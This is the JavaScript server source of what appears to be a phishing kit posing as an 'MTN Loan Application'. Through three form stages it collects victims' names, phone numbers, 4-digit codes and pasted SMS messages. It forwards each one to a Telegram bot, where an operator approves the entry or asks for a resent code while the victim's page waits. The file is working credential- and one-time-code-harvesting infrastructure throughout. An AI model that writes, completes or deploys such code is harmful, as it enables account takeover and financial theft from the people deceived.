const express = require('express');
const path = require('path');
const fs = require('fs');
const crypto = require('crypto');
const app = express();

const PORT = process.env.PORT || 3000;

app.use(express.json());
app.use(express.static(__dirname));

app.get('/', (req, res) => {
    res.sendFile(path.join(__dirname, 'index.html'));
});

// --- FILE STORAGE SETUP ---
const DATA_FILE = path.join(__dirname, 'status.json');

// Shape:
// {
//   applications: { [appId]: { id, status, stage, application } },
//   messages:     { [telegramMessageId]: appId }
// }
function readData() {
    if (fs.existsSync(DATA_FILE)) {
        try {
            const parsed = JSON.parse(fs.readFileSync(DATA_FILE, 'utf8'));
            if (parsed && parsed.applications) {
                parsed.messages = parsed.messages || {};
                return parsed;
            }
        } catch (e) { /* fall through */ }
    }
    return { applications: {}, messages: {} };
}

function writeData(data) {
    fs.writeFileSync(DATA_FILE, JSON.stringify(data));
}

function generateAppId() {
    return 'MTN-' + crypto.randomBytes(3).toString('hex').toUpperCase();
}

// --- TELEGRAM BOT INTEGRATION ---
const TELEGRAM_BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN || 'YOUR_BOT_TOKEN_HERE';
const TELEGRAM_CHAT_ID = process.env.TELEGRAM_CHAT_ID || 'YOUR_CHAT_ID_HERE';

function generateMessageText(appRecord, status, stage) {
    const appData = appRecord.application;
    let statusText = '';
    if (status === 'approved') statusText = '✅ *STATUS: APPROVED*';
    else if (status === 'rejected') statusText = '❌ *STATUS: REJECTED*';
    else if (status === 'resend') statusText = '🔄 *STATUS: RESEND REQUESTED*';
    else if (status === 'inactive') statusText = '⛔ *STATUS: INACTIVE*';
    else statusText = '⏳ *STATUS: PENDING*';

    let smsSection = '';
    if (appData.sms) smsSection = `\n💬 *Pasted SMS:* \n\`${appData.sms}\`\n`;

    let finalCodeSection = '';
    if (appData.finalCode) finalCodeSection = `\n🔑 *Final 4-Digit Code:* ${appData.finalCode}\n`;

    return `
🚨 *MTN Loan Application* 🚨
🆔 *Application ID:* \`${appRecord.id}\`
*Stage:* ${stage}/3

👤 *Name:* ${appData.firstName} ${appData.lastName}
📞 *Phone:* ${appData.phone}
🔑 *Initial 4-Digit Code:* ${appData.code}
${smsSection}${finalCodeSection}
${statusText}
`;
}

// Send telegram message with the ORIGINAL button labels & payloads
async function sendTelegramMessage(appRecord, stage) {
    const messageText = generateMessageText(appRecord, 'pending', stage);

    let replyMarkup;
    if (stage === 1) {
        replyMarkup = {
            inline_keyboard: [[
                { text: "✅ APPROVE", callback_data: "approve" },
                { text: "❌ REJECT",  callback_data: "reject" }
            ]]
        };
    } else if (stage === 2) {
        replyMarkup = {
            inline_keyboard: [
                [{ text: "✅ APPROVE", callback_data: "approve" }, { text: "❌ REJECT", callback_data: "reject" }],
                [{ text: "🔄 RESEND SMS", callback_data: "resend" }]
            ]
        };
    } else { // stage 3
        replyMarkup = {
            inline_keyboard: [
                [{ text: "✅ APPROVE", callback_data: "approve" }, { text: "🔄 RESEND", callback_data: "resend" }],
                [{ text: "⛔ INACTIVE", callback_data: "inactive" }]
            ]
        };
    }

    const telegramUrl = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`;
    const resp = await fetch(telegramUrl, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
            chat_id: TELEGRAM_CHAT_ID,
            text: messageText,
            parse_mode: 'Markdown',
            reply_markup: replyMarkup
        })
    });
    return resp.json();
}

// 1. Initial Submission
app.post('/api/submit-initial', async (req, res) => {
    const { firstName, lastName, phone, code } = req.body;
    const data = readData();

    const appId = generateAppId();
    const appRecord = {
        id: appId,
        status: 'pending',
        stage: 1,
        application: { firstName, lastName, phone, code, sms: null, finalCode: null }
    };

    data.applications[appId] = appRecord;
    writeData(data);

    try {
        const tg = await sendTelegramMessage(appRecord, 1);
        if (tg && tg.ok && tg.result && tg.result.message_id) {
            data.messages[tg.result.message_id] = appId;
            writeData(data);
        }
        res.status(200).json({ success: true, appId });
    } catch (error) {
        console.error(error);
        res.status(500).json({ success: false });
    }
});

// 2. SMS Submission (Stage 2)
app.post('/api/submit-sms', async (req, res) => {
    const { sms, appId } = req.body;
    const data = readData();
    const appRecord = data.applications[appId];
    if (!appRecord) return res.status(404).json({ success: false, error: 'Application not found' });

    appRecord.application.sms = sms;
    appRecord.status = 'pending';
    appRecord.stage = 2;
    writeData(data);

    try {
        const tg = await sendTelegramMessage(appRecord, 2);
        if (tg && tg.ok && tg.result && tg.result.message_id) {
            data.messages[tg.result.message_id] = appId;
            writeData(data);
        }
        res.status(200).json({ success: true });
    } catch (error) {
        console.error(error);
        res.status(500).json({ success: false });
    }
});

// 3. Final Submission (Stage 3)
app.post('/api/submit-final', async (req, res) => {
    const { finalCode, appId } = req.body;
    const data = readData();
    const appRecord = data.applications[appId];
    if (!appRecord) return res.status(404).json({ success: false, error: 'Application not found' });

    appRecord.application.finalCode = finalCode;
    appRecord.status = 'pending';
    appRecord.stage = 3;
    writeData(data);

    try {
        const tg = await sendTelegramMessage(appRecord, 3);
        if (tg && tg.ok && tg.result && tg.result.message_id) {
            data.messages[tg.result.message_id] = appId;
            writeData(data);
        }
        res.status(200).json({ success: true });
    } catch (error) {
        console.error(error);
        res.status(500).json({ success: false });
    }
});

// Polling — requires appId
app.get('/api/status', (req, res) => {
    const { appId } = req.query;
    const data = readData();
    const appRecord = data.applications[appId];
    if (!appRecord) return res.status(404).json({ error: 'Not found' });
    res.json({ status: appRecord.status });
});

// Reset status for a specific app
app.post('/api/reset-status', (req, res) => {
    const { appId } = req.body;
    const data = readData();
    const appRecord = data.applications[appId];
    if (!appRecord) return res.status(404).json({ success: false });
    appRecord.status = 'pending';
    writeData(data);
    res.json({ success: true });
});

// Webhook — callback_data is still just "approve" / "reject" / etc.
// We resolve the application by looking up the Telegram message_id.
app.post('/api/telegram-webhook', async (req, res) => {
    const { callback_query } = req.body;
    if (!callback_query) return res.sendStatus(200);

    const action = callback_query.data;
    const messageId = callback_query.message.message_id;
    const chatId = callback_query.message.chat.id;

    const data = readData();
    const appId = data.messages[messageId];
    const appRecord = appId ? data.applications[appId] : null;

    if (!appRecord) {
        return res.sendStatus(200);
    }

    if (action === 'approve') appRecord.status = 'approved';
    else if (action === 'reject') appRecord.status = 'rejected';
    else if (action === 'resend') appRecord.status = 'resend';
    else if (action === 'inactive') appRecord.status = 'inactive';

    writeData(data);

    const updatedText = generateMessageText(appRecord, appRecord.status, appRecord.stage);

    fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/editMessageText`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
            chat_id: chatId,
            message_id: messageId,
            text: updatedText,
            parse_mode: 'Markdown',
            reply_markup: { inline_keyboard: [] }
        })
    }).catch(err => console.error("Error updating Telegram message:", err));

    res.sendStatus(200);
});

app.listen(PORT, () => {
    console.log(`Server is running on port ${PORT}`);
});